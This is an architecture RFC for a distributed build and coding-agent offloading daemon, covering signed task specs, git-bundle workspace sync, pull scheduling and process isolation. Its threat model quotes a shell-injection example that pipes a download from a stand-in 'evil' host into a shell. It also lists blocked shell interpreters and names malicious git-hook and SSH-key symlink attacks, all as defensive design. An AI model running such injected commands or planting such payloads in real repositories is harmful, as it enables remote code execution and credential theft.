# RFC: `peer-bus node` — Zero-Port Multi-Machine Compute & Agent Offloading

**Status:** Architecture RFC (ready for implementation on `feat/peer-bus-nodes`, targeting `v1.7.0`)  
**Date:** 2026-12-19  
**Non-Negotiable Invariants (Product Identity Gate):**
1. **Zero runtime npm dependencies** (`package.json` `dependencies` stays empty; Node 22.13+ & Bun stdlib only: `node:os`, `node:child_process`, `node:crypto`, `node:fs`, `node:path`).
2. **Zero schema-lock DDL migrations & full 3-backend parity** (SQLite, Markdown, Postgres/Neon) — all node telemetry, offload specs, and results live inside existing `sessions.meta`, `tasks.labels`, `tasks.meta`, and bounded message attachments.
3. **Strict MCP tool budget (`<= 8` tools)** — zero new MCP tools; agents inspect nodes via `peer_sessions({ role: "node" })`, create/track offload tasks via `peer_tasks`, and receive completion wakes via existing `peer-bus` delivery (`omp`, `agy`, Claude Code, Codex, `wait-wake`).
4. **Pull-only, zero open ports, deny-by-default security** — nodes make outbound-only store connections (works across LAN, Tailscale, NAT, and CGNAT with zero inbound SSH or HTTP listeners), never auto-enable via `peer-bus setup`, and refuse unverified or unallowlisted execution.

---

## 1. Problem Statement & Design Goals

Running 4–8 parallel coding agents (`agy`, Claude Code, Codex, `omp`) saturates CPU cores and RAM on a single workstation long before API limits are hit (`cargo test`, `vitest`, `docker build`, Playwright, parallel agent loops). Meanwhile, spare Omarchy desktops, Linux dev boxes, Mac Studios, or Spark nodes on the same Postgres/Neon bus sit idle.

`peer-bus v1.6.0` already implements the hardest distributed primitives:
- Shared Postgres/Neon store with zero exposed daemon ports
- Atomic `claimTask` (`BEGIN IMMEDIATE` / lockfile / `FOR UPDATE SKIP LOCKED`), TTL leases, monotonic fencing epochs (`claim_lost`), `LeaseKeeper` auto-renewal, `needs` DAG dependencies, and `waiting_human` approval gates
- `role:` / `capabilities` roster metadata (`sessions.meta`)
- Bounded SHA-256 verified attachments (`src/attachments.ts`, up to 4 × 1 MB per message) with symlink & sensitive-file denylists
- `TRUST-ZONE-1`, `NO-COMMAND-PUSH-1`, `BRIEF-EDIT-AUTOBLOCK-1`, `scanTextForSecrets`, `HomoglyphInjectionScanner`, and `handoff/v1`

**Goal:** Layer a minimal, security-hardened **worker node daemon (`peer-bus node`)** and **offload client (`peer-bus offload`)** directly on top of those primitives so onboarding another Omarchy/Linux/macOS box is a single command, with predictable failure semantics and zero cluster-orchestrator bloat.

---

## 2. System Architecture & Module Boundaries

```text
  Workstation (saturated: 8/8 cores)                     Idle Omarchy / Linux / macOS Nodes
  ┌──────────────────────────────────────────┐           ┌──────────────────────────────────────────┐
  │ Coding Agent or `peer-bus offload`       │           │ `peer-bus node` (pull-only daemon)       │
  │  1. Pack git bundle + dirty diff +       │           │  1. Heartbeat NodeTelemetry (15s)        │
  │     filtered untracked files (<= 1 MB)   │           │  2. Poll ready offload tasks (headroom   │
  │  2. Sign OffloadSpecV1 (HMAC / Ed25519)  │           │     jitter + cap/policy pre-check)       │
  │  3. Create task + wait (or --async)      │           │  3. Atomic claimTask + LeaseKeeper       │
  │  4. Safe race-free --fallback-local      │           │  4. Reconstruct isolated git worktree    │
  └────────────────────┬─────────────────────┘           │  5. Run in scoped PGID / systemd-run     │
                       │ outbound TLS                    │  6. Redact secrets -> complete/fail +    │
                       ▼                                 │     wake requester -> teardown worktree  │
        ┌────────────────────────────────────────────────┴──────────────────────────────────────────┐
        │                  peer-bus Store (Postgres/Neon · SQLite · Markdown)                       │
        │   bus.sessions (meta.node) · bus.tasks (leases/epochs/meta.offload) · bus.messages        │
        └───────────────────────────────────────────────────────────────────────────────────────────┘
```

### Clean Module Split (Zero Circular Dependencies)

| Module | Responsibility | Pure / Testable Surface |
| :--- | :--- | :--- |
| `src/node-spec.ts` | Versioned `node/v1`, `offload/v1`, `offload-result/v1` types, canonical hashing, HMAC-SHA256 & Ed25519 signing/verification, `NO-REMOTE-EXEC-1` | 100% pure unit-testable |
| `src/node-policy.ts` | Deny-by-default allowlist evaluator (`--allow-cmd`, `--allow-agents`, `--allow-repo`, path/patch validator rejecting `..`, `.git/`, symlink `120000` modes), env scrubber, `redactSecrets()` | 100% pure security tests |
| `src/node-sync.ts` | Workspace capture (`git bundle` for unpushed commits + tracked `git diff` + filtered `untracked.json`) and worker reconstruction (bare mirror mutex + ephemeral `git worktree` + slot-scoped build caches + crash GC) | Tested on real temp git repos |
| `src/node.ts` | `peer-bus node` daemon: `collectNodeTelemetry()`, capability auto-detection, headroom-weighted pull scheduler, process-group runner (`systemd-run --user --scope` on Linux/Omarchy), `LeaseKeeper` `onClaimLost` kill, graceful two-stage `SIGINT` drain, `install-systemd` / `install-launchd` | Tested with mock/real commands & multi-node SQLite races |
| `src/offload.ts` | `peer-bus offload` client: auto-detects repo/branch/dirty state, publishes attachment carrier message + signed offload task, waits via event/task poll, handles Ctrl-C remote cancellation and race-free `--fallback-local` | End-to-end client + node tests |
| `src/lease-keeper.ts` | Minimal extension: add optional `expectedEpoch` + `onClaimLost(taskId, reason)` callback to `LeaseKeeper` (also fires when task is `cancelled`!) | Existing + new unit tests |

---

## 3. Data Contracts (Zero DDL Migrations)

### 3.1 Node Telemetry (`sessions.meta.node` — `node/v1`)

Registered with `agent: "node"`, `role: "node"`, `capabilities: [...]` (auto-detected + user flags). Heartbeated every 15s (using `node:os`, zero subprocesses on steady beats):

```ts
export interface NodeTelemetryV1 {
  schema: "node/v1";
  slots_max: number;
  slots_busy: number;
  active_task_ids: number[];
  cpu_count: number;
  load_1m: number;
  load_ratio: number;          // load_1m / max(1, cpu_count)
  mem_free_mb: number;
  mem_total_mb: number;
  platform: NodeJS.Platform;   // "linux" | "darwin" | "win32"
  arch: string;                // "x64" | "arm64"
  distro?: string | null;      // e.g. "omarchy", "arch", "ubuntu", "macos"
  gpu?: string | null;         // e.g. "nvidia-rtx-4090", "apple-m4-max"
  allow_modes: ("compute" | "agent")[];
  allow_agents: string[];      // e.g. ["claude", "codex", "agy", "omp"]
  allow_repos: string[];       // glob patterns, e.g. ["danieljohnmorris/*"]
  max_load_ratio: number;      // default 0.85
  min_free_mem_mb: number;     // default 1024
  draining: boolean;
  auth_mode: "hmac" | "ed25519" | "hmac+ed25519" | "local_unsigned";
}
```

### 3.2 Offload Task Spec (`tasks.meta.offload` — `offload/v1`)

Stored on a standard `peer-bus` task (`channel: "offload"` by default, `labels: { kind: "offload", mode: "compute" | "agent", ... }`):

```ts
export interface OffloadWorkspaceSpec {
  sync_mode: "git-bundle" | "git-ref" | "tailscale-rsync" | "none";
  repo?: string;                  // normalized slug, e.g. "danieljohnmorris/peer-bus"
  clone_url?: string;             // optional fallback remote URL (allowlisted)
  base_ref?: string;              // remote-reachable base SHA/ref
  head_sha?: string;              // expected local HEAD SHA after unbundling
  carrier_message_id?: number;    // #offload message carrying attachments
  bundle_sha256?: string;         // attachment "commits.bundle" SHA-256
  tracked_patch_sha256?: string;  // attachment "tracked.patch" SHA-256
  untracked_sha256?: string;      // attachment "untracked.json" SHA-256
  tailscale_source?: string;      // opt-in "user@host:/abs/path" for tier-3 sync
}

export interface OffloadSpecV1 {
  schema: "offload/v1";
  mode: "compute" | "agent";
  // Execution (compute: strict argv with shell:false; agent: allowlisted harness + prompt)
  argv?: string[];
  harness?: "claude" | "codex" | "agy" | "omp";
  prompt?: string;
  model?: string;
  push_branch?: string;           // target feature branch for agent commits (never main/master by default)
  return_diff?: boolean;          // attach output git diff (compute or agent)
  // Workspace & placement
  workspace: OffloadWorkspaceSpec;
  require_caps?: string[];
  require_os?: string;
  require_arch?: string;
  require_host?: string;
  min_free_mem_mb?: number;
  timeout_seconds: number;        // clamped 10..14400 (default 900)
  offload_depth: number;          // recursion guard: 0 -> 1, nodes reject >= MAX_OFFLOAD_DEPTH (1)
  reply_to_session?: string;      // bus session ID to wake on completion/failure
  // Replay & cryptographic binding
  nonce: string;                  // 16 random bytes hex
  created_at: string;             // ISO-8601
  expires_at: string;             // ISO-8601 (default +1h; nodes ignore expired specs)
  auth?: {
    scheme: "hmac-sha256" | "ed25519";
    key_id?: string;              // pubkey fingerprint for ed25519
    sig: string;                  // signature over canonical JSON of spec (minus auth)
  };
}
```

### 3.3 Offload Result (`tasks.meta.offload_result` — `offload-result/v1`)

```ts
export interface OffloadResultV1 {
  schema: "offload-result/v1";
  host: string;
  node_id: string;
  slot: number;
  exit_code: number | null;
  signal?: string | null;
  timed_out?: boolean;
  cancelled?: boolean;
  duration_ms: number;
  stdout_tail: string;            // secret-redacted, <= 8 KB
  stderr_tail: string;            // secret-redacted, <= 8 KB
  secrets_redacted_count: number;
  result_branch?: string;
  result_commit?: string;
  artifact_message_id?: number;   // #offload message with full log (<= 256 KB) & optional result.patch
}
```

---

## 4. Task & Worker Lifecycle State Machine

```text
                                 ┌──────────────────────────────┐
                                 │  Client: `peer-bus offload`  │
                                 └──────────────┬───────────────┘
                                                │ 1. Publish attachments (#offload) + createTask (open)
                                                ▼
                                         ┌────────────┐
              ┌─────── queue-timeout ────┤    open    ├──── Ctrl-C ───► cancelled
              │       + cancelTask ok    └─────┬──────┘
              ▼                                │ 2. Idle node wins atomic claimTask()
     [run locally]                             │    (headroom-weighted jitter, epoch++)
                                               ▼
                                         ┌───────────┐
      ┌── BRIEF-EDIT-AUTOBLOCK ──────────┤  claimed  ├─── LeaseKeeper tick: claim_lost / cancelled ──┐
      ▼                                  └─────┬─────┘                                               │
┌───────────────┐                              │ 3. Reconstruct worktree + run PGID/systemd-run      ▼
│ waiting_human │                              │                                          [SIGTERM->SIGKILL -pgid]
└───────────────┘                              ├─── exit 0 ──► completeTask + wake requester + gc worktree
                                               ├─── non-0  ──► failTask     + wake requester + gc worktree
                                               └─── node crash ─► lease expires ─► open (reclaimed, epoch++)
```

### Key Distributed Invariants

1. **Zero duplicate local/remote execution on `--fallback-local`:** When `queue-timeout` expires, the client calls `store.cancelTask(task.id)`. Only if `cancelTask` succeeds does it run locally; if a node claimed the task in the final millisecond, `cancelTask` observes `claimed` (or client checks `task.status === "claimed"`) and continues waiting for the remote node.
2. **Zero runaway orphan processes (`PGID` + `systemd-run` + `onClaimLost`):**
   - Every job spawns in its own process group (`detached: true` on Unix) or inside `systemd-run --user --scope --unit peer-bus-task-<id>-e<epoch>` on Linux/Omarchy.
   - On timeout, Ctrl-C remote cancellation, or `LeaseKeeper` `claim_lost`, the node terminates the entire process group (`SIGTERM` to `-pgid`, 5s grace, `SIGKILL` to `-pgid` + `systemctl --user stop` if scoped).
3. **Zero bare-mirror lock races:** Per-repo async mutex (plus atomic lockdir on disk) serializes `git fetch` / `git worktree add` / `git worktree remove` against `~/.peer-bus/node-cache/<repo>.git`, while slot jobs execute 100% concurrently in separate worktrees.
4. **Zero cold-compile serialization across parallel slots:**
   - Read-mostly package caches are shared host-wide (`CARGO_HOME`, `BUN_INSTALL_CACHE_DIR`, `UV_CACHE_DIR`, `GOMODCACHE`, `npm_config_cache`).
   - Write-locked build directories are **slot-scoped** (`~/.peer-bus/node-cache/slot-<slot>/<repo>/cargo-target` -> `CARGO_TARGET_DIR`), giving warm incremental builds with zero `.cargo-lock` contention between parallel slots!
5. **Automatic crash recovery on node startup:** On boot, `peer-bus node` sweeps any leftover `~/.peer-bus/node-work/task-*` directories and prunes stale git worktree refs (`git worktree prune`).
6. **Two-stage graceful drain:**
   - First `SIGINT`/`SIGTERM` (or `peer-bus node drain <host>`): sets `draining = true` (refuses new claims), waits for active slots to finish, marks session `offline`, exits `0`.
   - Second `SIGINT`: kills active process groups, calls `releaseTask()` so other nodes reclaim immediately, cleans up worktrees, exits `130`.

---

## 5. Workspace Sync Pipeline (Exact Fidelity Without Mandatory Push)

### Tier 1 (Default): `git-bundle` + `tracked.patch` + `untracked.json`

Why plain `git diff HEAD` isn't enough: agents constantly create **new untracked files** (`test/foo.test.ts`) and sit on **unpushed local commits**.

1. **Client capture (`src/node-sync.ts`):**
   - `remoteBase`: `git merge-base HEAD @{upstream}` (fallback `origin/HEAD`, then `origin/main`, then `HEAD`).
   - **Unpushed commits (`commits.bundle`):** If `remoteBase !== HEAD`, run `git bundle create <tmp>/commits.bundle <remoteBase>..HEAD`.
   - **Dirty tracked edits (`tracked.patch`):** `git diff --binary HEAD` (if non-empty).
   - **Untracked non-ignored files (`untracked.json`):** `git ls-files --others --exclude-standard -z`. For each file:
     - Reject symlinks (`lstatSync().isSymbolicLink()` -> skip with warning).
     - Skip sensitive files via `isSensitiveAttachmentPath(relPath)` (`.env*`, `*.pem`, `*.key`, credentials — never shipped!).
     - Skip binary/oversized files (>256 KB per file or total `untracked.json` > 1 MB).
     - Scan UTF-8 content via `scanTextForSecrets()` (fail-closed unless `--allow-sensitive`).
     - Record `{ path, content, mode: "0644" | "0755", sha256 }`.
   - Attach non-empty artifacts (at most 3 attachments, each <= `CEILING_MAX_ATTACH_BYTES` = 1 MB) to a single `#offload` carrier message and embed their SHA-256 hashes inside the signed `OffloadSpecV1`.
   - If any artifact exceeds 1 MB: fail fast with a clear hint (`push your branch first or pass --sync tailscale-rsync`).

2. **Worker reconstruction (`src/node-sync.ts`):**
   - Resolve bare mirror `~/.peer-bus/node-cache/<repo>.git` (from local `--repos` seed or allowlisted `origin` remote; acquire per-repo mutex).
   - Fetch `base_ref` if missing in mirror (`git fetch --no-tags origin <base_ref>`).
   - Create isolated worktree: `git worktree add --detach ~/.peer-bus/node-work/task-<id>-e<epoch> <base_ref>`.
   - Verify SHA-256 of every downloaded attachment against the signed `OffloadSpecV1` before touching disk.
   - Apply in strict order:
     1. `commits.bundle`: `git fetch <bundlePath> HEAD && git checkout --detach FETCH_HEAD` (verify `HEAD === head_sha`).
     2. `tracked.patch`: run `validateUnifiedPatch()` (rejects `..`, absolute paths, `.git/` / `.gitmodules` edits, symlink `120000` modes), then `git apply --check` + `git apply`.
     3. `untracked.json`: validate each relative path (normalized, no `..`, no `.git/`, `!isSensitiveAttachmentPath`, verify per-file SHA-256), write with `O_NOFOLLOW`.
   - In `finally`: `git worktree remove --force <worktree>` (under per-repo mutex) + `rmSync(worktree, { recursive: true, force: true })`.

### Tier 2 (`none`) & Tier 3 (`tailscale-rsync`, opt-in Slice 4)
- `none`: executes in a clean `mkdtemp` directory (for standalone scripts / container benchmarks).
- `tailscale-rsync`: opt-in for >1 MB dirty repos on a shared tailnet; requires explicit `--allow-tailscale-rsync` on the node and verified Tailscale peer hostname.

---

## 6. Security Threat Model & Hard Controls

| Threat | Mitigation in `peer-bus node` |
| :--- | :--- |
| **Compromised external bridge / webhook submits offload task** | **`NO-REMOTE-EXEC-1`:** Tasks with `trust` in `external_bridge`/`untrusted` are unconditionally rejected; cross-machine tasks require valid HMAC-SHA256 (`PEER_BUS_NODE_SECRET`) or pinned Ed25519 signature over canonical `OffloadSpecV1` + attachment hashes. |
| **Mid-flight brief tampering after task creation** | Signature binds `argv`/`prompt`/`workspace` hashes + `BRIEF-EDIT-AUTOBLOCK-1` parks any brief mutation into `waiting_human` (`human_only`); node verifies signature *after* `claimTask` and *before* spawn. |
| **Shell injection (`cargo test; curl evil \| sh`)** | `compute` mode accepts strictly `argv: string[]` executed with `shell: false`. Shells (`sh`, `bash`, `zsh`, `fish`, `cmd`, `powershell`, `eval`) are blocked from `--allow-cmd` unless `--dangerously-allow-any-cmd` is explicitly passed. |
| **Malicious patch writes `.git/hooks/post-checkout` or creates symlink to `~/.ssh/id_rsa`** | `validateUnifiedPatch()` + `untracked.json` validator reject `.git/`, `.gitmodules`, `..`, absolute paths, symlink mode `120000`, and `isSensitiveAttachmentPath()`. `git` runs with `-c core.hooksPath=/dev/null -c core.fsmonitor=false -c core.symlinks=false` during reconstruction! |
| **Secret leakage via child env or noisy failure logs** | Child env is scrubbed (strips `PEER_BUS_URL`, `DATABASE_URL`, `NEON_URL`, `PEER_BUS_NODE_SECRET`, cloud tokens). `redactSecrets()` scrubs `stdout_tail`, `stderr_tail`, and attached logs before posting to the bus. |
| **Runaway fork bomb / OOM / infinite recursive offload** | Linux/Omarchy `systemd-run --user --scope` enforces `CPUQuota` + `MemoryMax`; `timeout_seconds` enforces hard PGID kill; `offload_depth >= 1` blocks recursive fan-out. |
| **Replay of old signed offload task** | Every `OffloadSpecV1` carries a `nonce` + `expires_at` (default 1h); nodes reject expired specs and track recently executed nonces. |

> **Subtle git hardening callout:** Running git reconstruction with `-c core.hooksPath=/dev/null -c core.fsmonitor=false -c core.symlinks=false` completely neutralizes repo-config / hook-based RCE during `git worktree add` / `git checkout` / `git apply`!

---

## 7. Load-Aware Pull Scheduling (Zero Neon Storm)

1. **Fast-path idle polling:**
   - When `slots_busy >= slots_max` or `draining` or `load_ratio > max_load_ratio` or `mem_free_mb < min_free_mem_mb`: **0 task queries** (only 15s telemetry heartbeat).
   - When eligible: single-query watermark (`listTasks({ status: "ready", channel, limit: 20 })` every `POLL_MS = 2500ms`, zero per-task N+1 queries).
2. **Headroom-weighted jitter (decentralized load balancing):**
   - `headroom = clamp((1 - load_ratio) * ((slots_max - slots_busy) / slots_max), 0, 1)`
   - Candidate task wait before `claimTask()`: `jitterMs = Math.round((1 - headroom) * 1500 + Math.random() * 150)`
   - Idle Omarchy boxes (`headroom ≈ 0.95`) claim in ~100ms; busy boxes (`headroom ≈ 0.25`) wait ~1.2s and absorb overflow only if idle nodes are full or lack required capabilities.
3. **Pre-claim filtering:** Node checks `require_caps`, `require_os`, `require_arch`, `require_host`, `min_free_mem_mb`, `allow_modes`, `allow_cmd`/`allow_agents`, `allow_repos`, and cryptographic signature **before** calling `claimTask`, preventing claim/release churn.

---

## 8. CLI, MCP & Supervisor Console Surface

```sh
# 1. Generate a shared cluster secret once (adds PEER_BUS_NODE_SECRET to ~/.config/peer-bus/postgres.env)
peer-bus node init-secret

# 2. Start a worker node on any Omarchy / Linux / macOS machine (auto-detects OS/arch/tools/GPU)
peer-bus node \
  --slots 4 \
  --allow-repo "danieljohnmorris/*" \
  --allow-cmd cargo,bun,npm,pnpm,pytest,go,make,vitest \
  --allow-agents claude,codex,agy,omp \
  --systemd-scope

# 3. Install as a persistent user service on Omarchy/Arch Linux (or macOS launchd)
peer-bus node install-systemd --slots 4 --allow-repo "danieljohnmorris/*" --allow-cmd cargo,bun,pytest
peer-bus node install-launchd --slots 4 --allow-repo "danieljohnmorris/*" --allow-cmd cargo,bun,pytest

# 4. Inspect cluster nodes & capacity
peer-bus roster --role node

# 5. Offload a heavy build/test (auto-bundles unpushed commits + dirty diff + untracked files;
#    falls back cleanly to local if no idle node claims within 8s)
peer-bus offload --cap rust -- cargo test --workspace
peer-bus offload --cap linux,docker --no-fallback -- docker build .

# 6. Offload an entire autonomous coding-agent task asynchronously onto an idle Omarchy box
peer-bus offload --agent codex --cap linux,rust --async \
  --branch feat/kani-proofs -- "Add Kani CBMC proofs for lease.rs and push branch"

# 7. Drain a node gracefully before rebooting or gaming on that machine
peer-bus node drain omarchy-2
```

- **MCP agents (0 new MCP tools):** Call `peer_sessions({ role: "node" })` to inspect cluster headroom, submit offload jobs via `peer_tasks` or `peer-bus offload`, and automatically wake up on completion via `peer-bus` (`reply_to_session`).
- **Supervisor Console (`peer-bus ui`):** Adds a compact **Nodes** capacity bar showing live CPU load, RAM, `slots busy/max`, capabilities, active job IDs, and `--supervisor` Drain / Resume / Cancel buttons.

---

## 9. Vertical-Slice Implementation Roadmap (`v1.7.0`)

| Slice | Deliverables | Verification Gate |
| :--- | :--- | :--- |
| **Slice 1: Spec, Policy, `LeaseKeeper` Hook & Sync Core** | `src/node-spec.ts` (HMAC + Ed25519 + canonical hashing + `NO-REMOTE-EXEC-1`), `src/node-policy.ts` (allowlists, `validateUnifiedPatch`, `redactSecrets`, env scrubber), `src/node-sync.ts` (`git bundle` + `tracked.patch` + `untracked.json` + bare mirror mutex + `core.hooksPath=/dev/null` + slot build caches), `LeaseKeeper` `onClaimLost` | Pure security test suite (path traversal, symlink `120000`, `.git/hooks`, shell injection, unsigned/bridge rejection, secret redaction) + real temp-git unpushed-commits + dirty + untracked round-trip tests |
| **Slice 2: `peer-bus node` Daemon & `peer-bus offload` Compute Mode** | `src/node.ts` (telemetry, auto-caps, headroom jitter pull loop, PGID + `systemd-run --user --scope` runner, two-stage drain, crash worktree GC, `install-systemd` / `install-launchd`), `src/offload.ts` (wait + Ctrl-C cancel + race-free `--fallback-local`), `bin/bus.ts`, `src/format.ts` | Multi-node SQLite & Postgres race test (idle node beats busy node; `claim_lost` kills PGID; crash lease expiry reclaims; `--fallback-local` has zero double execution) |
| **Slice 3: Remote `agent` Mode** | `mode: "agent"` runner for `claude`, `codex`, `agy`, `omp` in isolated worktrees with branch push (`--allow-git-push`, protected default branch guard), `result.patch` attachment, `handoff/v1` completion packet, and requester wake | End-to-end mock agent harness creates commit on feature branch, returns `handoff/v1`, wakes requester, cleans up worktree, blocks recursive `offload_depth >= 1` |
| **Slice 4: Supervisor Console Nodes Strip & Tailscale Sync** | `peer-bus ui` **Nodes** capacity bar + Drain/Cancel controls, `peer-bus watchdog` node-saturation & zero-eligible-node alerts, opt-in `--sync tailscale-rsync` | Playwright E2E verifies Nodes strip + drain toggle; watchdog test verifies zero-eligible-node reporting |

---

## 10. Non-Goals (Deliberately Cut)

- **No inbound HTTP/gRPC daemon ports on worker nodes** (pull-over-store only).
- **No Kubernetes / container registry / custom distributed filesystem** (`git bundle` + `git worktree` + optional Tailscale rsync cover 95% of coding workloads with zero ops).
- **No 9th MCP tool** (strict `<= 8` tool budget preserved).
- **No auto-enabling nodes in `peer-bus setup`** (remote execution is always explicit opt-in via `peer-bus node`).
